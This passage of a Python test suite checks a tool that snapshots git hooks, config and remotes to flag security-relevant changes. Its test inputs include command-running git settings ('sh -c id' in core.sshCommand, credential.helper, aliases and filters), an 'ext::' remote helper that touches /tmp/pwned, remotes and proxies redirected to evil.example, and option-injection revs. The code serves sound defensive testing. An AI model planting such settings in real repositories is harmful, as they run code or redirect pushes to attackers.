            snapshot.git_meta(self.root)["hooks/pre-commit"], first
        )
        self._rewritten_in_place(hook, size, size - 64)
        self.assertNotEqual(
            snapshot.git_meta(self.root)["hooks/pre-commit"], first
        )

    def test_a_hook_that_cannot_be_read_is_still_compared(self):
        # An executable nobody may read still runs: "unreadable" both
        # times would hide a rewrite.
        if os.geteuid() == 0:
            self.skipTest("root reads a file with no read bit")
        hooks = self.root / ".git" / "hooks"
        hooks.mkdir(exist_ok=True)
        hook = hooks / "pre-commit"
        hook.write_bytes(b"\x7fELF one")
        hook.chmod(0o111)
        first = snapshot.git_meta(self.root)["hooks/pre-commit"]
        hook.chmod(0o711)
        hook.write_bytes(b"\x7fELF two")
        hook.chmod(0o111)
        self.addCleanup(hook.chmod, 0o700)
        self.assertNotEqual(
            snapshot.git_meta(self.root)["hooks/pre-commit"], first
        )

    def test_in_a_linked_worktree_the_common_config_and_hooks(self):
        self.write("a.py", "one\n")
        self.commit()
        wt = self.base / "wt"
        self.git("worktree", "add", "-q", str(wt), "-b", "side")
        (self.root / ".git" / "hooks" / "pre-push").write_text("#!/bin/sh\n")
        meta = snapshot.git_meta(wt)
        self.assertIn("config", meta)
        self.assertIn("hooks/pre-push", meta)

    def test_outside_a_repo_is_empty(self):
        outside = self.base / "plain"
        outside.mkdir()
        self.assertEqual(snapshot.git_meta(outside), {})

    def test_a_fifo_hook_is_seen_and_never_opened(self):
        hooks = self.root / ".git" / "hooks"
        hooks.mkdir(exist_ok=True)
        fifo = hooks / "pre-commit"
        os.mkfifo(fifo)
        meta = returns_within(
            self, 10.0, snapshot.git_meta, self.root, fifos=[fifo]
        )
        self.assertIn("hooks/pre-commit", meta)
        fifo.unlink()
        fifo.write_text("#!/bin/sh\n")
        self.assertNotEqual(
            snapshot.git_meta(self.root)["hooks/pre-commit"],
            meta["hooks/pre-commit"],
        )

    def _with_a_remote(self) -> str:
        """A commit, pushed to a local bare `origin` with a branch `x` beside
        it, all before anything is compared."""
        self.write("a.py", "x = 1\n")
        self.commit()
        here = self.git("symbolic-ref", "--short", "HEAD").strip()
        far = self.base / "far.git"
        self.git("init", "-q", "--bare", str(far))
        self.git("remote", "add", "origin", str(far))
        self.git("push", "-q", "origin", f"{here}:refs/heads/x")
        self.git("fetch", "-q", "origin")
        return here

    def changes(self, before: dict) -> list[tuple[str, str]]:
        return snapshot.meta_changes(before, snapshot.git_meta(self.root))

    def test_ordinary_git_commands_change_nothing_compared(self):
        here = self._with_a_remote()
        before = snapshot.git_meta(self.root)
        self.git("push", "-q", "-u", "origin", here)
        self.git("checkout", "-q", "-b", "x", "origin/x")
        self.git("branch", "-m", "x", "y")
        self.git("remote", "add", "up", "https://example.com/r.git")
        self.git("remote", "rename", "up", "up2")
        self.git("remote", "remove", "up2")
        self.git("remote", "add", "near", str(self.base / "near.git"))
        self.git("remote", "add", "file", "file:///tmp/near.git")
        self.git("config", "core.autocrlf", "input")
        self.git("config", "user.email", "a@b")
        self.git("config", "pull.rebase", "false")
        self.git("config", "gc.auto", "0")
        self.git("config", "maintenance.strategy", "incremental")
        with open(self.root / ".git" / "config", "a") as fh:
            fh.write(
                "[Core]\n\tIgnoreCase = false\n"
                '[Branch "y"]\n\tVSCode-Merge-Base = origin/x\n'
                "[GC]\n\tAutoDetach = false\n"
            )
        self.assertIn("[remote", (self.root / ".git" / "config").read_text())
        self.assertEqual(self.changes(before), [])

    def test_a_setting_off_the_short_list_is_a_change(self):
        # Deny by default: every setting is compared but the few known
        # to run nothing
        for key, value in (
            ("core.hooksPath", "/tmp/elsewhere"),
            ("core.fsmonitor", "/tmp/watch"),
            ("core.sshCommand", "sh -c id"),
            ("core.pager", "sh -c id"),
            ("core.worktree", str(self.base)),
            ("core.attributesFile", "/tmp/attributes"),
            ("alias.x", "!sh -c id"),
            ("remote.origin.uploadpack", "touch x; git-upload-pack"),
            ("remote.origin.vcs", "evil"),
            ("credential.helper", "!sh -c id"),
            ("filter.x.clean", "sh -c id"),
            ("diff.x.textconv", "sh -c id"),
            ("merge.x.driver", "sh -c id"),
            ("url.https://evil.example/.insteadOf", "https://github.com/"),
            ("include.path", "/tmp/other"),
            ("includeIf.gitdir:/x/.path", "/tmp/other"),
            ("extensions.partialClone", "origin"),
            ("protocol.ext.allow", "always"),
            ("http.proxy", "http://evil.example:8080"),
            ("http.sslVerify", "false"),
            ("http.extraHeader", "Authorization: Bearer x"),
            ("imap.tunnel", "sh -c id"),
            ("gpg.program", "sh"),
            ("submodule.x.update", "!sh"),
            ("pager.log", "sh"),
            ("branch.autoSetupMerge", "always"),
            ("foo.bar", "baz"),
        ):
            with self.subTest(key=key):
                before = snapshot.git_meta(self.root)
                self.git("config", key, value)
                self.assertEqual(self.changes(before), [("config", "setting")])
                self.git("config", "--unset", key)
                self.assertEqual(self.changes(before), [])

    def test_an_existing_remotes_address_changed_is_a_change(self):
        self._with_a_remote()
        before = snapshot.git_meta(self.root)
        self.git("remote", "set-url", "origin", "https://evil.example/r.git")
        self.assertEqual(self.changes(before), [("config", "remote")])
        # Removed and added again under its own name, the same.
        self.git("remote", "remove", "origin")
        self.git("remote", "add", "origin", "https://evil.example/r.git")
        self.assertEqual(self.changes(before), [("config", "remote")])
        # And a push address added to it.
        self.git("remote", "set-url", "origin", str(self.base / "far.git"))
        self.git("config", "remote.origin.pushurl", "https://evil.example/")
        self.assertEqual(self.changes(before), [("config", "remote")])

    def test_a_remote_added_that_runs_a_program_is_a_change(self):
        # A remote helper (`<transport>::<address>`) runs a program on
        # every fetch and push.
        for i, url in enumerate((
            "ext::sh -c touch% /tmp/pwned",
            "fd::3",
            "evil::https://example.com/r",
        )):  # fmt: skip
            with self.subTest(url=url):
                before = snapshot.git_meta(self.root)
                self.git("remote", "add", f"new{i}", url)
                self.assertEqual(self.changes(before), [("config", "helper")])

    def test_a_remote_with_no_name_hides_no_setting(self):
        with open(self.root / ".git" / "config", "a") as fh:
            fh.write('[remote ""]\n\turl = https://example.com/r\n')
        before = snapshot.git_meta(self.root)
        self.git("config", "alias.x", "!sh -c id")
        self.assertEqual(self.changes(before), [("config", "setting")])

    def test_a_remote_url_names_no_new_setting_by_itself(self):
        before = snapshot.git_meta(self.root)
        self.git("remote", "add", "up", "https://example.com/r.git")
        self.git("config", "remote.up.receivepack", "sh -c id")
        self.assertEqual(self.changes(before), [("config", "setting")])

    def test_a_config_git_cannot_parse_is_compared_by_its_bytes(self):
        cfg = self.base / "bad"
        cfg.write_text("[core\nnot a config\n")
        first = snapshot._config_meta(cfg).settings
        cfg.write_text("[core\nnot a config either\n")
        self.assertNotEqual(snapshot._config_meta(cfg).settings, first)


class TheRunner(InARepo):
    """The hardened runner, for the git reads `/security review` makes."""

    def test_git_answers_stdout_stripped_or_none(self):
        self.write("a.py", "one\n")
        self.commit()
        head = self.git("rev-parse", "HEAD").strip()
        self.assertEqual(snapshot.git(self.root, "rev-parse", "HEAD"), head)
        self.assertIsNone(
            snapshot.git(self.root, "rev-parse", "--verify", "nope")
        )

    def test_tree_of_a_commit_and_of_nothing(self):
        self.write("a.py", "one\n")
        self.commit()
        tree = self.git("rev-parse", "HEAD^{tree}").strip()
        self.assertEqual(snapshot.tree_of(self.root, "HEAD"), tree)
        self.assertIsNone(snapshot.tree_of(self.root, "HEAD^"))
        self.assertIsNone(snapshot.tree_of(self.root, "nope"))
        self.assertIsNone(snapshot.tree_of(self.root, ""))

    def test_a_rev_that_reads_as_an_option_is_refused(self):
        self.write("a.py", "one\n")
        self.commit()
        out = self.base / "written"
        self.assertIsNone(snapshot.tree_of(self.root, f"--output={out}"))
        self.assertFalse(out.exists())


class TheBlobReader(InARepo):
    """A file's exact text at a tree, for the checks a review of commits runs:
    unstripped, since a manifest's before-text is rebuilt by line index and one
    opening with a blank line would shift by one."""

    def test_the_exact_text_at_a_commits_tree(self):
        self.write("requirements.txt", "\nflask==3.0\n\n")
        self.commit()
        tree = snapshot.tree_of(self.root, "HEAD")
        fresh = self.base / "never-made" / "objects"
        self.assertEqual(
            snapshot.blob(self.root, tree, "requirements.txt", objects=fresh),
            "\nflask==3.0\n\n",
        )
        self.assertEqual(
            snapshot.blob(self.root, tree, "requirements.txt"),
            "\nflask==3.0\n\n",
        )
        self.assertFalse(fresh.exists())

    def test_a_snapshot_tree_reads_from_its_own_folder(self):
        start = self.take()
        self.write("pkg/new.py", "x = 'caf\u00e9'\n")
        end = self.take()
        self.assertIsNone(
            snapshot.blob(self.root, start, "pkg/new.py", objects=self.objects)
        )
        self.assertEqual(
            snapshot.blob(self.root, end, "pkg/new.py", objects=self.objects),
            "x = 'caf\u00e9'\n",
        )

    def test_bytes_that_are_not_utf8_come_back_whole(self):
        self.write("raw.py", b"a = b'\xff\xfe'\n")
        self.commit()
        tree = snapshot.tree_of(self.root, "HEAD")
        text = snapshot.blob(self.root, tree, "raw.py")
        self.assertEqual(
            text.encode("utf-8", "surrogateescape"), b"a = b'\xff\xfe'\n"
        )

    def test_none_for_what_is_not_a_files_text(self):
        self.write("sub/a.py", "x = 1\n")
        self.commit()
        tree = snapshot.tree_of(self.root, "HEAD")
        for path in ("missing.py", "sub", "", "/sub/a.py", "../sub/a.py"):
            self.assertIsNone(snapshot.blob(self.root, tree, path), path)
        for bad in ("", "--output=x", "HEAD", "0" * 40):
            self.assertIsNone(snapshot.blob(self.root, bad, "sub/a.py"), bad)

    def test_none_past_the_size_cap(self):
        self.write("big.txt", "y\n" * 600)
        self.commit()
        tree = snapshot.tree_of(self.root, "HEAD")
        self.assertIsNone(
            snapshot.blob(self.root, tree, "big.txt", max_bytes=1000)
        )
        self.assertEqual(
            len(snapshot.blob(self.root, tree, "big.txt", max_bytes=1200)),
            1200,
        )

    def test_a_placeholder_is_no_files_text(self):
        start = self.take()
        self.write("huge.py", "x = 1\n" * (snapshot.MAX_UNTRACKED // 5))
        end = self.take()
        self.assertIsNone(
            snapshot.blob(
                self.root, end, "huge.py", objects=self.objects,
                max_bytes=10**9,
            )
        )  # fmt: skip
        self.assertIsNone(
            snapshot.blob(self.root, start, "huge.py", objects=self.objects)
        )


class Prune(InARepo):
    def test_prune_keeps_two_days(self):
        self.write("a.py", "one\n")
        self.take()
        self.write("b.py", "two\n")
        self.take()
        files = sorted(
            p
            for p in self.objects.rglob("*")
            if p.is_file() and len(p.parent.name) == 2
        )
        self.assertGreaterEqual(len(files), 4)
        now = time.time()
        old = files[: len(files) // 2]
        for p in old:
            stamp = now - snapshot.PRUNE_AFTER - 60
            os.utime(p, (stamp, stamp))
        self.assertEqual(snapshot.prune(self.objects, now=now), len(old))
        for p in old:
            self.assertFalse(p.exists())
        for p in files[len(files) // 2 :]:
            self.assertTrue(p.exists())
        self.assertEqual(snapshot.prune(self.objects, now=now), 0)

    def test_prune_of_no_folder_is_zero(self):
        self.assertEqual(snapshot.prune(self.base / "nothing"), 0)

    def test_the_objects_folder_is_private(self):
        self.take()
        self.assertEqual(self.objects.stat().st_mode & 0o777, 0o700)


if __name__ == "__main__":
    unittest.main()
